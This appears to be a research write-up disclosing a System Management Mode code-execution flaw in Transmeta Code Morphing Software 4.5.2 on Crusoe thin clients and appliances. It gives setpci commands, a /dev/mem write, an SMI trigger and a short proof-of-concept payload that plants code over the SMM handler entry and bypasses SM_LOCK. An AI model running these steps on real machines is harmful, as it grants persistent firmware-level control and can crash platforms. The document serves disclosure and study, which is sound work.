# System Management Mode

Code Morphing Software (CMS) emulates x86 System Management Mode in software, and the lock meant to seal it is clear on every part this project holds. Setting it does not close the route: ring 0 executed code of its choosing in System Management Mode on one part with `SM_LOCK` set, because the lock gates the aperture and not the register that places the carve-out. The SMRAM carve-out is reachable from ring 0, the SMBASE that anchors it is taken from OS-writable memory under a single alignment check, and a write placed inside the handler's segment persists.

Listings are from a CMS 4.5.2 image — [build your own](../references/README.md#firmware-images) in place of `cms-4.5.2.image`. [The instruction set](../isa/README.md) defines the spellings they print: the slot names `ALU0`, `LSU` and `BRU`; the `sel=` selector, which names the address space a load or store touches; and the integer registers `%rNN`, among them `%sink`.

## The lock is clear

`SM_RAM_CR` at `00:00.0 +0x72` reads `0x0a` on every part held — the SMRAM window enabled, `SM_OPEN` clear, and `SM_LOCK` clear:

```sh
$ setpci -s 00:00.0 72.b        # -> 0a  (bit 4 SM_LOCK = 0, bit 6 SM_OPEN = 0)
```

Transmeta's BIOS programmer's guide states `SM_LOCK` can be set by a PCI config write and cleared only by a power-on reset; this firmware never sets it.

Setting it is enforced, and reaches one byte. On a fresh boot `+0x72` read `0x0a`; a write of `0x1a`
set bit 4 alone and read back; a following write of `0x5a` left `0x1a`, so `SM_OPEN` was refused
where the same byte had taken `0x4a` minutes earlier
[[`poc/smram-sentinel/smram-control.asm`](../poc/smram-sentinel/smram-control.asm)]. The
reservation field at `+0x4c` stayed writable throughout, and that is what the
[route below](#code-execution-in-smm) turns on.

## SMRAM exposed by shrinking the reservation

On these parts SMRAM sits from the top of memory to `TOM + 1 MiB`, inside the range CMS reserves for itself, and the top of memory moves through the `CMSMEM` field. Lowering it by one reversible write carries the carve-out up with the top of memory and
releases the bytes it held into guest-addressable space:

```sh
$ setpci -s 00:00.0 4c.w=0080   # CMSMEM 0x0100 -> 0x0080: TOM rises, and SMRAM's old bytes become guest RAM
```

**While the field is shrunk, the live System Management Mode decode is aimed at DRAM nothing
initialized.** An errant system-management-interrupt in that window will hang or reset the
platform.

| part | CMS | aimed at | aperture | result |
|---|---|---|---|---|
| HP t5710 | 4.5.2 | `0xA8000` | open | handler entry code, the reference |
| HP t5710 | 4.5.2 | `0x070E8000` | closed, field shrunk | handler entry code, byte-identical — the orphaned image, the live carve-out having followed the top of memory to `0x078E0000`; all-ones at stock before the field moved and all-ones again once it was restored, so the bytes answer only while it is shrunk |
| HP t5710 | 4.5.2 | `0xAF800`, 16-byte sentinel | open | sentinel persists |
| HP t5710 | 4.5.2 | `0x070EF800`, where the sentinel was written | closed | sentinel reads back, the field shrunk — the orphaned location |
| SG210 | 4.5.2 | `0xAF800`, 16-byte sentinel | open | sentinel persists across closing and reopening |
| SG210 | 4.5.2 | `0x3E8EF800`, the alias | open | sentinel reads back; all-ones with the aperture closed |
| SG210 | 4.5.2 | `0x3E8E8000`, the entry's own address | closed, field shrunk | the entry's bytes, `eb 37 68 00 a8 68 14 00 cb` — all-ones at stock |

The exposure holds for reads and for writes, without setting `SM_OPEN`.

SMBASE is `0xA0000` on both parts and the entry sits at SMBASE + `0x8000`, so every physical
address above is the same offset over its own part's boundary at `+0x4a`: `0x07000000` where the
reservation ships at 16 MiB and `0x3E800000` where it ships at 24 MiB
[[`poc/tom-shrink/boundary-recompute.asm`](../poc/tom-shrink/boundary-recompute.asm)]. The
entry's alias is boundary + `0xE8000` and the sentinel's is boundary + `0xEF800`.

Shrinking the reservation does not uncover the carve-out, it moves it. With the field shrunk and
`SM_OPEN` set, `0xA8000` — which aliases into the live carve-out — reads all zero, where the same
address with the aperture open and the field stock reads 245 distinct bytes of handler. So what
`0x070E8000` returns is the old location's contents, released as ordinary x86-visible DRAM. Had
the carve-out been fixed instead, that aperture read would have shown the handler while shrunk.

The alias is `boundary + 0xe0000 + (addr - 0xa0000)`, with the boundary read from `00:00.0 +0x4a` in 64 KiB units [[`hardware/boundary-readback.asm`](../hardware/boundary-readback.asm)]: `0x070EF800` on the HP part and `0x3E8EF800` on the appliance, each `0xEF800` above its own boundary. A write at either end of that pair appears at the other, checked at `0xAF000` and `0xAF800`. Reaching it there needs `SM_OPEN` and no reservation change: the bit alone makes exactly one megabyte answer, `[boundary, boundary + 1 MiB)`, with all 128 KiB of `[0xA0000, 0xC0000)` equal to `[boundary+0xE0000, boundary+0x100000)` byte for byte and `0x3E900000` upward unchanged.

## SMBASE comes from OS-writable memory

`RSM` restores the save-state area and takes SMBASE from it with one check, 32 KB alignment, before writing it into the SMBASE register [[`smbase-check.asm`](smbase-check.asm)][[`rsm-copy.asm`](rsm-copy.asm)]:

```sh
$ python3 tools/cms-dis cms-4.5.2.image 0xad2c0-0xad2f8
```

```asm
0ad2c0  LSU   ld    %r31,[%r27] sel=20     ; SMBASE, from the save-state area
0ad2d0  ALU0  andil_2.c %sink,%r31,0x00007fff  ; the only test: 32 KB alignment
0ad2e0  BRU   br.ne 0x0911d0               ; misaligned -> reject
0ad2f0  LSU   sti   [sel29:39],%r31        ; else SMBASE -> cell 39, no range check
```

`andil_2.c` is an and with a 32-bit immediate whose result is discarded to `%sink`, leaving only the condition a following branch reads. Both halves are measured on hardware. So the test here asks whether the low fifteen bits of SMBASE are all clear, which is 32 KB alignment.

Cell 39 then bases the 63 stores the SMM path issues into the x86 save area [[`save-state.asm`](save-state.asm)]:

```sh
$ python3 tools/cms-dis cms-4.5.2.image 0xaba80-0xabac8
```

```asm
0aba80  LSU   ldi   %r42,[sel21:39]       ; cell 39 = SMBASE
0aba90  ALU0  addil %r38,%r42,0x0000fef4  ; SMBASE + 0xfef4
0abaa0  ALU0  addil %r40,%r42,0x0000fe00  ; SMBASE + 0xfe00
0abac0  LSU   st    [%r38],%r37 sel=56    ; store into the x86 save area
```

A guest-chosen, 32 KB-aligned SMBASE therefore relocates the save area wherever the OS can write.

The 16-byte sentinel landed at one address in the handler's data region, and the handler's code sits in the same decoded segment, read from the image. A Blue Coat SG210 (Crusoe TM5900, CMS 4.5.2) takes the same write at `0xAF800` through the open aperture and returns it after the aperture is closed and reopened, where that address reads all-ones until written. [`poc/smram-sentinel`](../poc/smram-sentinel/README.md) runs both checks -- the aperture toggle and the alias read.

## Code execution in SMM

**Ring 0 runs code of its choosing in System Management Mode, and a set `SM_LOCK` does not stop
it.** The lock gates the aperture at `+0x72`. The carve-out's position is a function of the
reservation size at `+0x4c`, which the lock leaves writable, so the register the attack uses is not
the register the lock covers. The write lands while the carve-out is pointed elsewhere:

1. With the field shrunk, `0x070E8000` holds the orphaned image of a carve-out that has moved, and
   `0xA8000` with `SM_OPEN` set reads all zero.
2. Those same bytes answer guest reads **and writes** while the field is shrunk, so ring 0 writes
   them.
3. Restoring the field brings the carve-out back over them, and the next interrupt executes what
   ring 0 wrote.

```sh
$ setpci -s 00:00.0 4c.w=0080      # TOM 0x07000000 -> 0x07800000, and the carve-out follows it
$ # 14 bytes written at 0x070E8000 = the released alias of SMBASE 0xA0000 + 0x8000, via /dev/mem
$ setpci -s 00:00.0 4c.w=0100      # TOM returns, landing the carve-out back over those bytes
$ # outb 0xa1 to port 0x402f       # the FADT's own ACPI_ENABLE to its own SMI_CMD
```

Entry is 16-bit with the data segments based at zero, so three instructions suffice [[`entry-state.asm`](entry-state.asm)]:

```text
c7 06 10 05 de c0   mov word [0x0510], 0xC0DE
c7 06 12 05 0d f0   mov word [0x0512], 0xF00D
0f aa               rsm
```

`0x0510` read `de c0 0d f0` after the interrupt, and `RSM` returned to the interrupted context with
the part still running. The entry those bytes replaced, read while the field was shrunk, decodes as
the handler it is:

```text
e9 00 00            jmp  +0
90                  nop
ea 09 00 00 a8      jmp  A800:0009
b8 00 a0            mov  ax, 0xA000
8e d0               mov  ss, ax
66 bc f0 ef 00 00   mov  esp, 0xEFF0
b8 00 f0            mov  ax, 0xF000
8e c0               mov  es, ax
be ff c1            mov  si, 0xC1FF
26 0f 01 1c         lidt es:[si]
```

Ring 0 planted a hook over those entry bytes and the next system management interrupt executed it,
with `SM_LOCK` set on an HP t5710 thin client (Crusoe TM5700, CMS 4.5.2) and with the lock clear on
two Blue Coat SG210 appliances (Crusoe TM5900, CMS 4.5.2). Setting the lock first and then
executing is the thin client's run alone. Each platform answers its own command port: the
appliances take `0x1E` then `0xE1` at `0x0B1`, where the thin client takes `0xA1` at `0x402F`, so a
tool carrying one platform's constants aims at the other's dead port. A boot gives one execution on
either, so an attempt after the first needs a power cycle.

Both platforms carry the same north bridge, `1279:0395`, each reading it in its own run, so the reservation register the shrink writes is the same register on both. That is a statement about `00:00.0` and nothing further.

Both parts hold a handler entry in the released megabyte, at SMBASE + `0x8000`. Under the shrink
`0x3E8E8000` on the SG210 opens `eb 37 68 00 a8 68 14 00 cb` — a jump over a table and a far return
to `A800:0014` — where the same address reads all-ones at stock.

[Back to the overview](../README.md)

## Annotated listings

- [`entry-state.asm`](entry-state.asm): Writes the segment state a system-management interrupt enters with, the code base from the SMBASE cell
- [`rsm-copy.asm`](rsm-copy.asm): Copies the save-state area out of guest memory and into the firmware's own frame
- [`save-state.asm`](save-state.asm): Bases two addresses on the SMBASE cell and stores into the x86 save area
- [`smbase-check.asm`](smbase-check.asm): Tests the save-state area's SMBASE for 32 KB alignment and writes it into the SMBASE register

## AI disclaimer

LLMs generated this file from project research notes, which is what passes for documentation in this project.
